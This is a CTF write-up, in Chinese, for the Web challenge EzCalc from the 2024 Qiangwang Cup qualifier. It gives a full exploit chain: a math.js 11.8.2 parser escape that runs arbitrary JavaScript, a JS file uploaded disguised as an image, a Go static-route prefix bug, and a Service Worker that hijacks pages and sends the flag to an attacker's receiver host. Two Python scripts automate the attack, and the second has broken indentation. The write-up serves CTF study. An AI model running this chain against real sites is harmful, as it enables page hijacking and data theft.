---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: EzCalc
方向: Web
来源: https://github.com/CTF-Archives/2024-qwbs8, https://cn-sec.com/archives/3363093.html, https://blog.wm-team.cn/index.php/archives/85, https://jaspersec.top/posts/357825894.html
抓取时间: 2026-12-13
完整度: 完整
---

# EzCalc（Web · 强网杯 2024 初赛）

## 题面

> Yet another calculator

## 分析

「又一个计算器」：前端把表达式发给后端算，页面里那个混淆过的 `ea` 就是计算入口，底层用的是 **math.js 11.8.2**。

math.js 有一个**被主动修复但没有 CVE 号**的洞（上游 commit `6dcbc6b7933bd076b18f3eed0393895ca62d4f51`）：`parse()` 出来的表达式对象可以被 `constructor(...)` 拿去当 Function 构造，从而执行任意 JS。结合 bot 就形成了**客户端 RCE → 窃取 flag** 的链条。

题目 bot 的动作：把我们的表达式拿去算，**先检查结果是不是 `114514`**，通过后再关掉页面、新开页面把 flag 填进输入框。所以要先糊弄过 `114514` 检查，再在 flag 页面把值外带。

完整链条：

1. 用 math.js 的洞执行任意 JS：`e=parse("constructor('...')")._compile({},{}); f=e(null,cos); f()`；

2. 先 `setInterval` 把 `.ant-alert-message` 的 innerHTML 改成 `114514`，骗过校验；

3. 注册 **Service Worker** 做一层代理劫持（2021 强网杯同思路），把 bot 后面打开的页面替换成我们自己的 HTML，把输入框里的 flag 送到自己的接收端。


**关键上传/劫持绕过**：

- `main.go` 的 `blacklistedExt` 里**没有 `.js`**，所以可以把 JS 伪装成截图上传；

- 上传时 `Content-Type: image/png`、文件内容以 `GIF89a=1;` 开头，绕过图片类型嗅探；

- SW 的作用域受注册 URL 的 path 限制：注册 `/static/xxx.js` 只能控 `/static/` 下的页面。但 `StaticMiddleware` 用的是 `strings.HasPrefix(path, relativePath)` —— 只匹配 `/static` **前缀而不是 `/static/`**，配合 `http.StripPrefix`，`/staticxxx.js` 会被剥成 `xxx` ⇒ **用 `/static` + uuid + `.js` 注册即可控制 `/` 下所有页面**。


### 静态路由解析漏洞（main.go）

```
func StaticMiddleware(relativePath, root string) gin.HandlerFunc {
    return func(c *gin.Context) {
        if strings.HasPrefix(c.Request.URL.Path, relativePath) {
            fs := gin.Dir(root, false)
            fileServer := http.StripPrefix(relativePath, http.FileServer(fs))
            fileServer.ServeHTTP(c.Writer, c.Request)
        } else {
            c.Next()
        }
    }
}
```


## 利用步骤

**① 第一步：构造算术 payload（先骗过 114514 检查）**

```
e=parse("constructor('d=()=>document.querySelector(`.ant-alert-message`);setInterval(()=>{if(d())d().innerHTML=114514},100);alert(1)')")._compile({},{});f=e(null,cos);f()
```


**② 把 SW 伪装成图片上传**（观察真实请求形态）：

```
POST https://ezcalc-1.hurrison.com/api/screenshot/upload HTTP/1.1
Host: ezcalc-1.hurrison.com
Connection: keep-alive
Content-Length: 225

------WebKitFormBoundaryArJCeyxjNJe0uoGK
Content-Disposition: form-data; name="file"; filename="a.js"
Content-Type: image/png

GIF89a=1;
console.log("installedstart");
self.addEventListener('install', event => {
  // Skip waiting so the SW activates immediately on install
  self.skipWaiting();
});

self.addEventListener('activate', event => {
  // Activate immediately after installation
  event.waitUntil(self.clients.claim());
});

const html = `

<html>
<body>
<input id="expr" placeholder="Math Expression" class="ant-input css-ni1kz0 ant-input-outlined ant-input-compact-item ant-input-compact-first-item" type="text" value="">
<button id="calc" type="button" class="ant-btn css-ni1kz0 ant-btn-primary ant-btn-color-primary ant-btn-variant-solid ant-btn-compact-item ant-btn-compact-last-item"><span>Calculate</span></button>
</body>
<script>
calc.onclick = function(){
window.location.href = "http://123.45.67.89:9990/flag?flag="+encodeURI(expr.value)
}
</script>
</html>
`;

self.addEventListener('fetch', event => {
console.log(event);
  // Intercept the request for /index.html
  if (event.request.url.endsWith('/')) {
    event.respondWith(
      new Response(html, {
        headers: { 'Content-Type': 'text/html' }
      })
    );
  }
});

------WebKitFormBoundaryArJCeyxjNJe0uoGK--
```


**③ 注册 SW 并劫持 `/`**（注意 URL 用的是 `/static` + uuid，而非 `/static/`）：

```
e=parse("constructor('d=()=>document.querySelector(`.ant-alert-message`);setInterval(()=>{if(d())d().innerHTML=114514},100);navigator.serviceWorker.register(`/staticea8a77c8-80e4-4d8f-9c72-dfbfaf1bb0a2.js`)')")._compile({},{});f=e(null,cos);f()
```


**④ 完整自动化脚本**（上传 → 生成 payload → POST /api/report；bot 没响应就多打几次）：

```
import requests
from io import BytesIO

RECEIVER='http://xx.xxx.xx.xx'

TARGET='https://ezcalc-1.hurrison.com'

def upload_file(content):
    bio = BytesIO()
    bio.write(content.encode())
    r = requests.post(TARGET + '/api/screenshot/upload', files={'file': ('a.js', bio.getvalue(), 'image/png')})
    return r.json()

def gen_payload(script):
    payload = '''
    e=parse("constructor('d=()=>document.querySelector(`.ant-alert-message`);setInterval(()=>{if(d())d().innerHTML=114514},100);%s')")._compile({},{});f=e(null,cos);f()
    '''.replace('%s', script).strip()
    return payload

service_worker_html = '''
GIF89a=1;
self.addEventListener('install', event => {
  self.skipWaiting();
});

self.addEventListener('activate', event => {
  event.waitUntil(self.clients.claim());
});

const html = `
<html>
<body>
<input id="expr" type="text" value=""><button id="calc">Calculate</button>
</body>
<script>
calc.onclick = () => { window.location.href = "%s/?flag="+encodeURIComponent(expr.value) }
</script>
</html>
`;

self.addEventListener('fetch', event => {
  if (event.request.url.endsWith('/')) {
    event.respondWith(
      new Response(html, {
        headers: { 'Content-Type': 'text/html' }
      })
    );
  }
});
'''.replace('%s', RECEIVER).strip()

def post_payload(expr_payload):
    url = TARGET + '/api/report'
    json = {"expression": expr_payload, "result": "[]", "email": "A", "comment": "B", "screenshots": []}
    r = requests.post(url, json=json)
    return r.json()

def main():
    json = upload_file(service_worker_html)
    fp = '/' + json['data']['path'].replace('/', '')
    print(f"Service Worker: {fp}")
    payload = gen_payload(f'''navigator.serviceWorker.register(`{fp}`)''')
    print(f"Payload: {payload}")
    json = post_payload(payload)
    report_id = json['data']['id']
    print(f"Report ID: {report_id}")
    print(f"URL: {TARGET}/api/report/{report_id}")

if __name__ == '__main__':
    main()
```


jaspersec 的同款脚本（`TARGET` 换成自建环境即可）：

```
import requests
from io import BytesIO

RECEIVER='http://xxx.xxx.xxx.xxx:xxx'

TARGET='https://ezcalc.jaspersec.us.kg/'

def upload_file(content):
    bio = BytesIO()
    bio.write(content.encode())
    r = requests.post(TARGET + '/api/screenshot/upload', files={'file': ('a.js', bio.getvalue(), 'image/png')})
 return r.json()

def gen_payload(script):
    payload = '''
    e=parse("constructor('d=()=>document.querySelector(`.ant-alert-message`);setInterval(()=>{if(d())d().innerHTML=114514},100);%s')")._compile({},{});f=e(null,cos);f()
    '''.replace('%s', script).strip()
 return payload

service_worker_html = '''
GIF89a=1;
self.addEventListener('install', event => {
  self.skipWaiting();
});

self.addEventListener('activate', event => {
  event.waitUntil(self.clients.claim());
});

const html = `
<html>
<body>
<input id="expr" type="text" value=""><button id="calc">Calculate</button>
</body>
<script>
calc.onclick = () => { window.location.href = "%s/?flag="+encodeURIComponent(expr.value) }
</script>
</html>
`;

self.addEventListener('fetch', event => {
  if (event.request.url.endsWith('/')) {
    event.respondWith(
      new Response(html, {
        headers: { 'Content-Type': 'text/html' }
      })
    );
  }
});
'''.replace('%s', RECEIVER).strip()

def post_payload(expr_payload):
    url = TARGET + '/api/report'
    json = {"expression": expr_payload, "result": "[]", "email": "A", "comment": "B", "screenshots": []}
    r = requests.post(url, json=json)
 return r.json()

def main():
    json = upload_file(service_worker_html)
    fp = '/' + json['data']['path'].replace('/', '')
 print(f"Service Worker: {fp}")
    payload = gen_payload(f'''navigator.serviceWorker.register(`{fp}`)''')
 print(f"Payload: {payload}")
    json = post_payload(payload)
    report_id = json['data']['id']
 print(f"Report ID: {report_id}")
 print(f"URL: {TARGET}/api/report/{report_id}")

if __name__ == '__main__':
    main()
```


SW 的 html 模板里 `calc.onclick` 会把输入框的值拼到 `RECEIVER/?flag=` 上跳走，bot 在新页面输入 flag 后点一下就把 flag 带出去了。键盘监听、meta 跳转等替代手法同样可行。


## flag

公开题解未贴 flag 明文（都是打自己环境拿到的）。
